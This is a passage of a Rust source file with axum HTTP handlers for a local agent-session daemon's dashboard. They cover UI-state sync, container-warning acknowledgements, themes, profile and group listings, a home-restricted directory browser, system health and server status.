/// preferences).
pub async fn get_web_ui_state(State(_state): State<Arc<AppState>>) -> impl IntoResponse {
    let result = tokio::task::spawn_blocking(|| {
        let config = crate::session::Config::load()?;
        Ok::<_, anyhow::Error>(config.app_state.web_ui_state)
    })
    .await;
    match result {
        Ok(Ok(map)) => (StatusCode::OK, Json(serde_json::json!(map))).into_response(),
        // Best-effort: an unreadable config yields an empty blob, so the
        // dashboard falls back to its localStorage cache.
        _ => (StatusCode::OK, Json(serde_json::json!({}))).into_response(),
    }
}

#[derive(Deserialize)]
pub struct LeftContainerAcknowledgementsQuery {
    surface: aoe_daemon_client::LeftContainerSurface,
}

/// The Daemon owns both surfaces' independent warning acknowledgement stores.
/// Never return orphaned keys left by an interrupted purge or an older client.
pub async fn get_left_container_acknowledgements(
    State(state): State<Arc<AppState>>,
    axum::extract::Query(query): axum::extract::Query<LeftContainerAcknowledgementsQuery>,
) -> axum::response::Response {
    let namespace = state.profile_namespace.clone().read_owned().await;
    let result = tokio::task::spawn_blocking(move || -> anyhow::Result<HashMap<String, u64>> {
        let _namespace = namespace;
        use crate::session::SessionStore;
        let config = crate::session::Config::load()?;
        let profiles = {
            let rows = state.instances.blocking_read();
            // Stores are keyed only by ID, so no surface may acknowledge one of
            // several Sessions with the same ID, even across profiles.
            let mut unique = HashMap::new();
            for row in rows.iter() {
                unique
                    .entry(row.id.as_str())
                    .and_modify(|row| *row = None)
                    .or_insert(Some(row));
            }
            let mut profiles = HashMap::<String, std::collections::HashSet<String>>::new();
            for row in unique.values().flatten().filter(|row| {
                row.status != crate::session::Status::Deleting
                    && (!state.cityhall_mode || row.is_structured())
            }) {
                profiles
                    .entry(row.source_profile.clone())
                    .or_default()
                    .insert(row.id.clone());
            }
            profiles
        };
        let mut acknowledgements = HashMap::new();
        // One authoritative read per source profile, not one read per Session.
        for (profile, ids) in profiles {
            let store = crate::server::session_store::NativeSessionStore::open(
                state.clone(),
                &profile,
                None,
            )?;
            let rows = store.load()?;
            let mut unique = HashMap::new();
            for row in rows.iter().filter(|row| ids.contains(&row.id)) {
                unique
                    .entry(row.id.as_str())
                    .and_modify(|row| *row = None)
                    .or_insert(Some(row));
            }
            for row in unique.values().flatten().filter(|row| {
                row.status != crate::session::Status::Deleting
                    && (!state.cityhall_mode || row.is_structured())
            }) {
                if let Some(count) =
                    left_container_acknowledged(&config.app_state, &row.id, query.surface)
                        .filter(|count| *count > 0 && *count <= row.left_container_count)
                {
                    acknowledgements.insert(row.id.clone(), count);
                }
            }
        }
        Ok(acknowledgements)
    })
    .await;
    match result {
        Ok(Ok(map)) => Json(map).into_response(),
        Ok(Err(error)) => {
            tracing::warn!(target: "http.api.system", %error, "Reading container warning acknowledgements failed");
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "load_failed",
                "Failed to read warning acknowledgements",
            )
        }
        Err(error) => {
            tracing::error!(target: "http.api.system", %error, "Reading container warning acknowledgements panicked");
            internal_error()
        }
    }
}

fn left_container_acknowledged(
    app: &crate::session::config::AppStateConfig,
    id: &str,
    surface: aoe_daemon_client::LeftContainerSurface,
) -> Option<u64> {
    match surface {
        aoe_daemon_client::LeftContainerSurface::Tui => app.left_containers_shown.get(id).copied(),
        aoe_daemon_client::LeftContainerSurface::Web => app
            .web_ui_state
            .get(&format!("left-container:{id}"))
            .and_then(|value| value.parse().ok()),
    }
}

/// A Session-scoped preference write, not a settings capability. Namespace then
/// instance exclusion matches purge, and travels onto the blocking worker so a
/// cancelled request cannot release it before the serialized state write lands.
pub async fn acknowledge_left_container(
    State(state): State<Arc<AppState>>,
    axum::extract::Path(id): axum::extract::Path<String>,
    body: Result<
        Json<aoe_daemon_client::LeftContainerAcknowledgementRequest>,
        axum::extract::rejection::JsonRejection,
    >,
) -> axum::response::Response {
    use aoe_daemon_client::{ApiErrorCode, LeftContainerAcknowledgement, LeftContainerSurface};
    if state.read_only {
        return super::read_only_response();
    }
    let Json(body) = match body {
        Ok(body) => body,
        Err(rejection) => return rejection.into_response(),
    };
    #[cfg(test)]
    crate::server::acp_events::retry_test_gate::RevertGate::wait(&format!(
        "{id}#left-container-before-lock"
    ))
    .await;
    let namespace = state.profile_namespace.clone().read_owned().await;
    let instance = state.instance_lock(&id).await.lock_owned().await;
    if let Some(response) = super::sessions::cityhall_block_non_structured(&state, &id).await {
        return response;
    }
    let profile = {
        let rows = state.instances.read().await;
        let mut matches = rows.iter().filter(|row| row.id == id);
        let row = matches.next();
        if matches.next().is_some() {
            return super::api_error_with_code_header(ApiErrorCode::StaleTarget,
                "The same session ID appears in more than one profile. Its warning acknowledgement is ambiguous.");
        }
        let Some(row) = row.filter(|row| row.status != crate::session::Status::Deleting) else {
            return super::session_not_found();
        };
        row.source_profile.clone()
    };
    let cityhall_mode = state.cityhall_mode;
    let result = tokio::task::spawn_blocking(move || {
        use crate::session::SessionStore;
        let _guards = (namespace, instance);
        let store = crate::server::session_store::NativeSessionStore::open(state, &profile, Some(id.clone()))
            .map_err(|error| {
                tracing::warn!(target: "http.api.system", %error, "Opening warning acknowledgement Session failed");
                internal_error()
            })?;
        let rows = store.load().map_err(|error| {
            tracing::warn!(target: "http.api.system", %error, "Reading warning acknowledgement Session failed");
            internal_error()
        })?;
        let mut matches = rows.iter().filter(|row| row.id == id);
        let row = matches.next();
        if matches.next().is_some() {
            return Err(super::api_error_with_code_header(ApiErrorCode::StaleTarget,
                "The same session ID appears more than once. Its warning acknowledgement is ambiguous."));
        }
        if cityhall_mode && !row.is_some_and(|row| row.is_structured()) {
            return Err(super::cityhall_response());
        }
        let Some(row) = row.filter(|row| row.status != crate::session::Status::Deleting) else {
            return Err(super::session_not_found());
        };
        if body.count == 0 || body.count > row.left_container_count {
            return Err(super::api_error_with_code_header(
                ApiErrorCode::InvalidLeftContainerCount,
                "Acknowledge an observed container warning occurrence",
            ));
        }
        #[cfg(test)]
        crate::server::acp_events::retry_test_gate::BlockingGate::wait(&format!("{id}#left-container-persist"));
        #[cfg(test)]
        let completed = format!("{id}#left-container-worker-complete");
        let result = crate::session::update_app_state(|app| {
            let count = left_container_acknowledged(app, &id, body.surface)
                .filter(|count| *count > 0 && *count <= row.left_container_count)
                .unwrap_or(0).max(body.count);
            match body.surface {
                LeftContainerSurface::Tui => { app.left_containers_shown.insert(id, count); }
                LeftContainerSurface::Web => { app.web_ui_state.insert(format!("left-container:{id}"), count.to_string()); }
            }
            LeftContainerAcknowledgement { count }
        }).map_err(|error| {
            tracing::warn!(target: "http.api.system", %error, "Persisting container warning acknowledgement failed");
            api_error(StatusCode::INTERNAL_SERVER_ERROR, "save_failed", "Failed to persist warning acknowledgement")
        });
        drop(_guards);
        #[cfg(test)]
        crate::server::acp_events::retry_test_gate::BlockingGate::wait(&completed);
        result
    }).await;
    match result {
        Ok(Ok(acknowledgement)) => Json(acknowledgement).into_response(),
        Ok(Err(response)) => response,
        Err(error) => {
            tracing::error!(target: "http.api.system", %error, "Persisting container warning acknowledgement panicked");
            internal_error()
        }
    }
}

/// Merge a partial update into `app_state.web_ui_state`. The body is a flat JSON
/// object keyed by the frontend's localStorage keys: a string value sets the
/// key, `null` deletes it. Mirrors [`mark_volume_ignores_globs_acknowledged`]'s
/// exemptions (off the elevation wall, still blocked by `read_only`), and uses
/// `Config::load()` to avoid clobbering a corrupt config. Reserved container
/// warning keys and non-string, non-null values reject the whole patch.
pub async fn patch_web_ui_state(
    State(state): State<Arc<AppState>>,
    body: Result<
        Json<serde_json::Map<String, serde_json::Value>>,
        axum::extract::rejection::JsonRejection,
    >,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    let Json(patch) = match body {
        Ok(b) => b,
        Err(rej) => return rej.into_response(),
    };

    if patch.keys().any(|key| key.starts_with("left-container:")) {
        return api_error(
            StatusCode::BAD_REQUEST,
            "reserved_ui_state_key",
            "Container warning acknowledgements require the Session-scoped acknowledgement operation",
        );
    }

    // Reject anything that is not a string (set) or null (delete), so a client
    // regression surfaces instead of silently dropping part of the sync.
    let invalid: Vec<&String> = patch
        .iter()
        .filter(|(_, v)| !v.is_string() && !v.is_null())
        .map(|(k, _)| k)
        .collect();
    if !invalid.is_empty() {
        return (
            StatusCode::BAD_REQUEST,
            Json(serde_json::json!({
                "error": "invalid_value_type",
                "message": "web UI state values must be string or null",
                "keys": invalid,
            })),
        )
            .into_response();
    }

    let result = tokio::task::spawn_blocking(move || {
        crate::session::update_app_state(|state| {
            for (key, value) in patch {
                match value {
                    serde_json::Value::Null => {
                        state.web_ui_state.remove(&key);
                    }
                    serde_json::Value::String(s) => {
                        state.web_ui_state.insert(key, s);
                    }
                    // Already rejected above; kept exhaustive.
                    _ => {}
                }
            }
        })
    })
    .await;

    match result {
        Ok(Ok(())) => (StatusCode::OK, Json(serde_json::json!({"ok": true}))).into_response(),
        Ok(Err(e)) => {
            tracing::warn!(target: "http.api.system", "Persisting web UI state failed: {}", e);
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "save_failed",
                "Failed to persist UI state",
            )
        }
        Err(e) => {
            tracing::error!(target: "http.api.system", "Persisting web UI state panicked: {}", e);
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "internal",
                "Internal server error",
            )
        }
    }
}

/// Records that the user has acknowledged glob `volume_ignores` snapshot
/// expansion (#2045), so the new-session wizard's confirm modal is shown once
/// and never again. A single-purpose write, so the flag never widens
/// `PATCH /api/settings`: it flips one bool in `state.toml`, grants no
/// capability, stays exempt from the elevation wall, and `read_only` still
/// blocks it.
pub async fn mark_volume_ignores_globs_acknowledged(
    State(state): State<Arc<AppState>>,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }

    let result = tokio::task::spawn_blocking(|| {
        crate::session::update_app_state(|state| {
            state.has_acknowledged_volume_ignores_globs = true;
        })
    })
    .await;

    match result {
        Ok(Ok(())) => (
            StatusCode::OK,
            Json(serde_json::json!({"has_acknowledged_volume_ignores_globs": true})),
        )
            .into_response(),
        Ok(Err(e)) => {
            tracing::warn!(target: "http.api.system", "Marking volume_ignores globs acknowledged failed: {}", e);
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "save_failed",
                "Failed to persist acknowledgment",
            )
        }
        Err(e) => {
            tracing::error!(target: "http.api.system", "Marking volume_ignores globs acknowledged panicked: {}", e);
            api_error(
                StatusCode::INTERNAL_SERVER_ERROR,
                "internal",
                "Internal server error",
            )
        }
    }
}

// --- Themes ---

#[derive(serde::Serialize)]
pub struct ThemeChoice {
    name: String,
    /// What a picker shows: "dark" (zinc) and "light" for the default pair, else the name.
    label: String,
}

pub async fn list_themes() -> Json<Vec<ThemeChoice>> {
    Json(
        crate::theme::available_themes()
            .into_iter()
            .map(|name| ThemeChoice {
                label: crate::theme::theme_label(&name).to_string(),
                name,
            })
            .collect(),
    )
}

/// Upper bound on the `:name` path segment for `/api/themes/:name`.
/// Builtin names are <= 20 chars and custom theme filenames are
/// inherently capped by the host filesystem; 128 is far past any
/// real theme name. Past the cap we resolve Empire without logging
/// the body to keep tracing output sane under fuzzing.
const MAX_THEME_NAME_LEN: usize = 128;

/// `GET /api/themes/:name` returns the resolved theme projection (web
/// CSS vars, terminal CSS vars, syntax highlighter selection,
/// appearance) for the named theme. Unknown names resolve to the
/// `default` builtin with `source: "fallback"`, mirroring
/// `load_theme`'s behaviour.
///
/// Wrapped in `spawn_blocking`: the resolver does sync file I/O
/// (`discover_custom_themes` directory scan + TOML parse) which must
/// not run on a tokio worker thread.
pub async fn get_resolved_theme(
    axum::extract::Path(name): axum::extract::Path<String>,
) -> Json<crate::theme::ResolvedTheme> {
    if name.len() > MAX_THEME_NAME_LEN {
        tracing::warn!(
            len = name.len(),
            "GET /api/themes/{{name}} rejected: name exceeds {} bytes",
            MAX_THEME_NAME_LEN,
        );
        return Json(crate::theme::resolve_theme("zinc"));
    }
    tracing::debug!(theme = %name, "GET /api/themes/{{name}}");
    let resolved = tokio::task::spawn_blocking(move || crate::theme::resolve_theme(&name))
        .await
        .unwrap_or_else(|e| {
            tracing::warn!(error = %e, "theme resolve task panicked, falling back to default");
            crate::theme::resolve_theme("zinc")
        });
    Json(resolved)
}

/// `GET /api/theme/current` returns the resolved theme the dashboard paints.
/// Theme is a global preference, not profile-merged, so this reads the global
/// config. Sync work runs in `spawn_blocking`.
pub async fn get_current_theme(
    State(state): State<Arc<AppState>>,
) -> Json<crate::theme::ResolvedTheme> {
    tracing::debug!(target: "http.api.system", profile = %*state.served_profile(), "GET /api/theme/current");
    let resolved = tokio::task::spawn_blocking(move || {
        let name = crate::session::Config::load_or_warn().effective_web_theme_name();
        crate::theme::resolve_theme(&name)
    })
    .await
    .unwrap_or_else(|e| {
        tracing::warn!(error = %e, "current theme resolve task panicked, falling back to default");
        crate::theme::resolve_theme("zinc")
    });
    Json(resolved)
}

// --- Wizard support ---

#[derive(Serialize)]
pub struct ProfileInfo<'a> {
    pub name: &'a str,
    pub is_default: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub description: Option<&'a str>,
}

impl AsRef<str> for ProfileInfo<'_> {
    fn as_ref(&self) -> &str {
        self.name
    }
}

pub async fn list_profiles(State(state): State<Arc<AppState>>) -> impl IntoResponse {
    let snapshot = match state.runtime.snapshot(&state).await {
        Ok(snapshot) => snapshot,
        Err(error) => {
            tracing::debug!(target: "server.runtime", %error, "runtime snapshot failed");
            return StatusCode::SERVICE_UNAVAILABLE.into_response();
        }
    };
    let mut profiles: Vec<_> = snapshot
        .value
        .contents
        .profiles
        .iter()
        .map(|profile| ProfileInfo {
            name: &profile.name,
            is_default: profile.name == snapshot.value.contents.default_profile,
            description: profile.description.as_deref(),
        })
        .collect();
    crate::session::sort_profiles_for_display(&mut profiles);
    Json(profiles).into_response()
}

#[derive(Deserialize)]
pub struct BrowseQuery {
    pub path: String,
    pub limit: Option<usize>,
    pub filter: Option<String>,
    /// Include dotfile-prefixed directories in the listing. Mirrors the TUI
    /// picker's Ctrl+H toggle (`src/tui/components/dir_picker.rs`). Omitted
    /// means false, so existing callers keep the old behavior.
    #[serde(default)]
    pub show_hidden: bool,
}

#[derive(Serialize)]
pub struct DirEntry {
    pub name: String,
    pub path: String,
    pub is_dir: bool,
    pub is_git_repo: bool,
}

#[derive(Serialize)]
struct BrowseResponse {
    entries: Vec<DirEntry>,
    has_more: bool,
}

pub async fn filesystem_home(State(state): State<Arc<AppState>>) -> impl IntoResponse {
    if let Some(resp) = super::cityhall_block(&state) {
        return resp;
    }
    match dirs::home_dir() {
        Some(home) => (
            StatusCode::OK,
            Json(serde_json::json!({"path": home.to_string_lossy()})),
        )
            .into_response(),
        None => (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(serde_json::json!({"error": "Could not determine home directory"})),
        )
            .into_response(),
    }
}

pub async fn browse_filesystem(
    State(state): State<Arc<AppState>>,
    axum::extract::Query(query): axum::extract::Query<BrowseQuery>,
) -> impl IntoResponse {
    if let Some(resp) = super::cityhall_block(&state) {
        return resp;
    }
    let result = tokio::task::spawn_blocking(move || {
        let limit = query.limit.unwrap_or(100);
        let filter = query.filter.map(|f| f.trim().to_lowercase());
        let path = std::path::Path::new(&query.path);
        let canonical = path.canonicalize().map_err(|_| "Path does not exist")?;

        if !canonical.is_dir() {
            return Err("Path is not a directory");
        }

        let home = dirs::home_dir();
        // Security: restrict browsing to the user's home directory
        if let Some(home) = &home {
            if !canonical.starts_with(home) {
                return Err("Path is outside the home directory");
            }
        }

        let mut entries: Vec<DirEntry> = Vec::new();
        let read_dir = std::fs::read_dir(&canonical).map_err(|_| "Cannot read directory")?;

        for entry in read_dir.flatten() {
            let name = entry.file_name().to_string_lossy().to_string();
            if !query.show_hidden && name.starts_with('.') {
                continue;
            }
            let entry_path = entry.path();
            let is_dir = entry_path.is_dir();
            if !is_dir {
                continue;
            }
            if let Some(filter) = filter.as_deref() {
                if !filter.is_empty() && !name.to_lowercase().contains(filter) {
                    continue;
                }
            }
            // Probing `.git` opens the directory, which prompts under macOS
            // TCC. None of the standard $HOME folders is ever a repo.
            let is_git_repo =
                if crate::process::is_tcc_protected_home_dir(&canonical, &name, home.as_deref()) {
                    false
                } else {
                    entry_path.join(".git").exists()
                };
            entries.push(DirEntry {
                name,
                path: entry_path.to_string_lossy().to_string(),
                is_dir,
                is_git_repo,
            });
        }
        // Cached: `sort_by_cached_key` calls the keyfn O(n) times rather than
        // O(n log n), so the lowercase String is allocated once per entry.
        entries.sort_by_cached_key(|e| e.name.to_lowercase());
        let has_more = entries.len() > limit;
        entries.truncate(limit);
        Ok(BrowseResponse { entries, has_more })
    })
    .await;

    match result {
        Ok(Ok(resp)) => (StatusCode::OK, Json(serde_json::to_value(resp).unwrap())).into_response(),
        Ok(Err(msg)) => api_error(StatusCode::BAD_REQUEST, "browse_failed", msg),
        Err(e) => api_error(StatusCode::INTERNAL_SERVER_ERROR, "internal", e.to_string()),
    }
}

#[derive(Debug, PartialEq, Serialize)]
pub struct GroupInfo {
    pub path: String,
    /// Sessions directly in this group, not in its children.
    pub session_count: usize,
    pub archived: bool,
}

#[derive(Deserialize)]
pub struct GroupsQuery {
    profile: Option<String>,
}

/// `GET /api/groups[?profile=]`: the profile's groups for the wizard's Group field.
pub async fn list_groups(
    State(state): State<Arc<AppState>>,
    axum::extract::Query(query): axum::extract::Query<GroupsQuery>,
) -> impl IntoResponse {
    let _namespace = state.profile_namespace.read().await;
    let (profile, stored) = {
        let metadata = state.canonical_metadata.read().await;
        let served = state.served_profile().to_string();
        let name = query.profile.filter(|p| !p.is_empty()).unwrap_or_else(|| {
            if served.is_empty() {
                metadata.default_profile.clone()
            } else {
                served
            }
        });
        let Some(profile) = metadata.profiles.iter().find(|p| p.name == name) else {
            return Json(Vec::<GroupInfo>::new());
        };
        (profile.name.clone(), profile.groups.clone())
    };
    let session_groups: Vec<String> = state
        .instances
        .read()
        .await
        .iter()
        .filter(|inst| {
            inst.source_profile == profile
                && inst.trashed_at.is_none()
                && inst.archived_at.is_none()
        })
        .map(|inst| inst.group_path.clone())
        .collect();
    Json(group_infos(&session_groups, &stored))
}

/// Every group in the profile's tree (stored groups, the groups sessions are in,
/// and each parent of a nested path), with its direct session count, sorted by
/// path. The synthetic Archived, Trash and Scratch sections are left out.
fn group_infos(session_groups: &[String], stored: &[crate::session::Group]) -> Vec<GroupInfo> {
    let tree = crate::session::GroupTree::new_with_group_paths(
        session_groups.iter().map(String::as_str),
        stored,
    );
    let mut counts: HashMap<&str, usize> = HashMap::new();
    for path in session_groups {
        *counts.entry(path.as_str()).or_default() += 1;
    }
    let mut groups: Vec<GroupInfo> = tree
        .get_all_groups()
        .into_iter()
        .filter(|g| !g.path.is_empty() && !crate::session::is_synthetic_project_header(&g.path))
        .map(|g| GroupInfo {
            session_count: counts.get(g.path.as_str()).copied().unwrap_or_default(),
            archived: g.is_archived(),
            path: g.path,
        })
        .collect();
    groups.sort_by(|a, b| a.path.cmp(&b.path));
    groups
}

/// One agent row on the health readout. Every figure is optional for the same
/// reason as on `AgentMetric`: a sandboxed agent's numbers come from the
/// container runtime, which may have no sample to give.
#[derive(Serialize)]
pub struct SystemHealthAgent {
    pub id: String,
    pub title: String,
    pub cpu_fraction: Option<f64>,
    pub memory_bytes: Option<u64>,
    pub procs: Option<usize>,
    pub sandboxed: bool,
}

/// Host headroom plus per-agent usage, as the system-health strip reads it.
/// `status` is the server's own worst-of classification, so both dashboards
/// band a reading identically rather than each re-deriving the thresholds.
#[derive(Serialize)]
pub struct SystemHealth {
    pub status: &'static str,
    pub cpu_fraction: Option<f64>,
    pub memory_used_bytes: u64,
    pub memory_total_bytes: u64,
    pub load_average: Option<[f64; 3]>,
    pub swap_used_bytes: u64,
    pub swap_total_bytes: u64,
    pub agent_count: usize,
    pub proc_count: usize,
    pub agents: Vec<SystemHealthAgent>,
}

pub async fn system_health(State(state): State<Arc<AppState>>) -> axum::response::Response {
    use crate::process::metrics::pressure_band;

    // The per-agent rows are the population CityHall hides: the sampler's
    // `eligible_instance` selects the non-structured sessions that
    // `list_sessions` filters out and `sessions/search` refuses, so serving
    // this would hand a locked-down client their ids and titles. See #7.
    if let Some(resp) = super::cityhall_block(&state) {
        return resp;
    }

    let instances = state.instances.read().await.clone();
    // Sampling walks the host process table, shells out to tmux, and may read
    // container stats, so it runs off the async workers: a tmux stall would
    // otherwise hold one for as long as its timeout. The sampler's lock is
    // taken inside that work, not around it, so two concurrent polls still
    // cannot interleave their CPU deltas and report nonsense to both.
    let sampler_state = Arc::clone(&state);
    let snapshot = tokio::task::spawn_blocking(move || {
        let mut sampler = sampler_state.metrics_sampler.blocking_lock();
        sampler.sample(&instances)
    })
    .await
    .unwrap_or_default();

    Json(SystemHealth {
        status: pressure_band(&snapshot.memory).as_str(),
        cpu_fraction: snapshot.system.cpu_fraction,
        memory_used_bytes: snapshot.memory.used_bytes(),
        memory_total_bytes: snapshot.memory.total_bytes,
        load_average: snapshot.system.load_average,
        swap_used_bytes: snapshot.system.swap_used_bytes,
        swap_total_bytes: snapshot.system.swap_total_bytes,
        agent_count: snapshot.counts.agents,
        proc_count: snapshot.counts.procs,
        agents: snapshot
            .agents
            .into_iter()
            .map(|a| SystemHealthAgent {
                id: a.id,
                title: a.title,
                cpu_fraction: a.cpu_fraction,
                memory_bytes: a.rss_bytes,
                procs: a.procs,
                sandboxed: a.sandboxed,
            })
            .collect(),
    })
    .into_response()
}

#[derive(Serialize)]
pub struct DockerStatus {
    /// Whether the runtime's command is there; `None` when the check could not tell, as on a
    /// timeout. `available` also needs its daemon running.
    pub installed: Option<bool>,
    pub available: bool,
    /// The configured runtime's config value (`docker`, `podman`,
    /// `apple_container`), also when it is down.
    pub runtime: Option<String>,
    /// Its display name ("Apple Container"), for messages that name it.
    pub runtime_name: Option<&'static str>,
}

pub async fn docker_status() -> Json<DockerStatus> {
    let result = tokio::task::spawn_blocking(|| {
        let config = crate::session::Config::load_or_warn();
        let runtime = crate::containers::ContainerRuntime::from(config.sandbox.container_runtime);
        let installed = runtime.installed();
        let available = installed == Some(true) && runtime.is_daemon_running();
        DockerStatus {
            installed,
            available,
            runtime_name: Some(runtime.display_name()),
            runtime: Some(
                serde_json::to_value(config.sandbox.container_runtime)
                    .ok()
                    .and_then(|v| v.as_str().map(String::from))
                    .unwrap_or_else(|| "docker".to_string()),
            ),
        }
    })
    .await
    .unwrap_or(DockerStatus {
        installed: None,
        available: false,
        runtime: None,
        runtime_name: None,
    });
    Json(result)
}

/// Read-only runtime view of the `aoe serve` daemon's sleep-inhibit reconciler.
/// Derived from a snapshot the poll loop publishes plus the live backend latch;
/// never a control surface.
#[derive(Serialize)]
pub struct SleepInhibitStatus {
    /// The `session.prevent_sleep_when_active` toggle as the reconciler last
    /// read it: the raw config toggle only, not the reconciler's `desired`
    /// (which also folds in recent activity), nor whether an assertion is held.
    pub prevent_sleep_enabled: bool,
    /// Whether the daemon is holding an OS sleep assertion, as of the last
    /// reconcile. Refreshed on the poll loop's interval, so it can trail the
    /// death of the backing child (an external kill, or a backend that spawns
    /// then fails, as on WSL2 with no logind) by up to that interval. Requires
    /// both a retained inhibitor slot and an available backend, so a slot
    /// lingering under the unavailable latch does not report held.
    pub currently_held: bool,
    /// Whether a real OS backend is still believed able to hold the assertion
    /// on this host. Optimistic: `true` means no failure has latched yet, not
    /// that the backend was verified working. It is never actively probed, so
    /// while the toggle is off the backend is never exercised and this stays
    /// `true` even on a host where it would fail. `false` once a failure
    /// latches, and false on unsupported platforms.
    pub backend_available: bool,
}

/// Fold the reconciler snapshot bits and the live backend-availability read into
/// the reported status. `currently_held` gates the retained slot on the backend
/// being available, so the unavailable latch (which keeps a doomed slot around
/// to suppress respawns) and the no-op platform backend never report held.
fn derive_sleep_inhibit_status(
    prevent_sleep_enabled: bool,
    slot_present: bool,
    backend_available: bool,
) -> SleepInhibitStatus {
    SleepInhibitStatus {
        prevent_sleep_enabled,
        currently_held: slot_present && backend_available,
        backend_available,
    }
}

#[derive(Serialize)]
pub struct ServerAbout {
    pub version: String,
    pub auth_required: bool,
    pub passphrase_enabled: bool,
    /// Resolved value of `--auth`: `"token"`, `"passphrase"`, or
    /// `"none"`. The frontend Security panel renders the explicit mode
    /// label off this so `--auth=passphrase` is not mislabeled as
    /// `--no-auth`. Derived from `token_manager.is_no_auth()` plus
    /// `login_manager.is_enabled()` because the CLI mode is not
    /// retained in `AppState` (only its effects are).
    pub auth_mode: &'static str,
    pub read_only: bool,
    pub behind_tunnel: bool,
    /// CityHall client mode (`AOE_CITYHALL_MODE`). Drives the web
    /// dashboard's locked-down end-user client: composer + structured
    /// view only, name-only session creation, theme-only settings, and
    /// no terminal / diff / project-management surfaces. See #7.
    pub cityhall_mode: bool,
    pub profile: String,
    /// Resolved value of `acp.show_tool_durations` from the active
    /// profile's config. Drives the per-tool elapsed-time label in the
    /// web UI; cross-device since it lives in config.toml.
    pub acp_show_tool_durations: bool,
    /// Resolved `acp.wrap_tool_output`: the initial line-wrap state of tool
    /// output blocks in the web UI.
    pub acp_wrap_tool_output: bool,
    /// Resolved `acp.show_message_times`: whether the Structured view shows
    /// when each message was sent.
    pub acp_show_message_times: bool,
    /// Resolved value of `acp.replay_events` from the active
    /// profile's config. Per-session retention cap on the acp
    /// event log; 0 means unlimited. The web client mirrors this on
    /// its in-memory activity buffer so the rendered transcript
    /// honours the user's chosen ceiling instead of clipping at a
    /// hard-coded constant. See #1111.
    pub acp_replay_events: u32,
    /// Resolved value of `acp.compaction_reminder` from the active
    /// profile. Gates the structured view's compaction reminder; off by
    /// default. See #3253.
    pub acp_compaction_reminder: bool,
    /// Resolved value of `acp.compaction_reminder_percent` from the
    /// active profile. Context-window percentage at which the reminder
    /// appears.
    pub acp_compaction_reminder_percent: u8,
    /// Resolved `acp.notice_display`: how the structured view shows agent notices.
    pub acp_notice_display: crate::session::config::NoticeDisplay,
    /// Resolved `acp.notice_timeout_secs`, used when `acp_notice_display` is `timeout`.
    pub acp_notice_timeout_secs: u32,
    /// `"debug"` when built with `debug_assertions`, else `"release"`. The web
    /// UI renders a DEV badge from it so concurrent debug (8081) and release
    /// (8080) instances are distinguishable, PWA installs included.
    pub build_flavor: &'static str,
    /// Content-hashed entry bundle name (`index-<hash>.js`) of the
    /// embedded dashboard build. The client compares this against its
    /// own entry script tag and offers a reload when they differ, so
    /// installed PWAs (which have no refresh affordance) pick up new
    /// dashboard code after the binary updates.
    pub web_build_id: Option<&'static str>,
    /// Read-only runtime state of the daemon's sleep-inhibit reconciler.
    pub sleep_inhibit: SleepInhibitStatus,
    /// This daemon run's id, which the web client sends back as a create's
    /// `retry_origin` so a restarted daemon never re-runs an attempt it cannot see.
    pub create_boot_id: String,
    /// The Daemon's OS from its build target, as `std::env::consts::OS` names it
    /// (`"linux"`, `"macos"`), so a Client can offer settings that apply on one OS only.
    pub platform: &'static str,
    pub replaced_binary: Option<super::replaced_binary::ReplacedBinaryStatus>,
}

pub async fn get_about(State(state): State<Arc<AppState>>) -> Json<ServerAbout> {
    let auth_required = !state.token_manager.is_no_auth().await;
    let passphrase_enabled = state.login_manager.is_enabled();
    let auth_mode =
        crate::server::resolve_auth_mode(&state.token_manager, &state.login_manager).await;
    let replaced_binary = super::replaced_binary::replaced_binary_status(&state).await;
    let _namespace = state.profile_namespace.read().await;
    let profile = state.served_profile().to_string();
    let acp_cfg = crate::session::config::profile_config::resolve_config_or_warn(&profile).acp;
    let acp_show_tool_durations = acp_cfg.show_tool_durations;
    let acp_wrap_tool_output = acp_cfg.wrap_tool_output;
    let acp_show_message_times = acp_cfg.show_message_times;
    let acp_replay_events = acp_cfg.replay_events;
    let acp_compaction_reminder = acp_cfg.compaction_reminder;
    let acp_compaction_reminder_percent = acp_cfg.compaction_reminder_percent;
    let acp_notice_display = acp_cfg.notice_display;
    let acp_notice_timeout_secs = acp_cfg.notice_timeout_secs;
    let snapshot = state
        .sleep_inhibit_snapshot
        .load(std::sync::atomic::Ordering::Relaxed);
    let sleep_inhibit = derive_sleep_inhibit_status(
        snapshot & crate::server::SLEEP_INHIBIT_SNAPSHOT_ENABLED != 0,
        snapshot & crate::server::SLEEP_INHIBIT_SNAPSHOT_SLOT_PRESENT != 0,
        crate::process::sleep_inhibit_backend_available(),
    );
    Json(ServerAbout {
        version: env!("CARGO_PKG_VERSION").to_string(),
        auth_required,
        passphrase_enabled,
        auth_mode,
        read_only: state.read_only,
        behind_tunnel: state.behind_tunnel,
        cityhall_mode: state.cityhall_mode,
        profile,
        acp_show_tool_durations,
        acp_wrap_tool_output,
        acp_show_message_times,
        acp_replay_events,
        acp_compaction_reminder,
        acp_compaction_reminder_percent,
        acp_notice_display,
        acp_notice_timeout_secs,
        build_flavor: if cfg!(debug_assertions) {
            "debug"
        } else {
            "release"
        },
        web_build_id: crate::server::web_build_id(),
        sleep_inhibit,
        create_boot_id: state.create_progress.boot_id().to_string(),
        platform: std::env::consts::OS,
        replaced_binary,
    })
}

// --- Update status ---

/// Web-facing snapshot of `update::check_for_update`. `update_check_mode`
/// mirrors `updates.update_check_mode` so the frontend can hide its banner
/// (mode = `off`) or skip nagging while a background install runs
/// (mode = `auto`) without separately fetching settings. See #984 and #1140.
#[derive(Serialize)]
pub struct UpdateStatusResponse {
    pub update_check_mode: crate::session::config::UpdateCheckMode,
    pub current_version: String,
    pub latest_version: Option<String>,
    pub update_available: bool,
    pub release_url: Option<String>,
    /// Set when the GitHub check failed (e.g. rate-limited, offline).
    /// Frontend keeps polling on its normal cadence; the banner stays
    /// hidden until a successful poll. The error is exposed so the
    /// settings UI can surface a one-liner if useful later.
    pub error: Option<String>,
    /// The version the user has already dismissed the update banner for,
    /// from the shared `app_state.dismissed_update_version`. Server-side so a
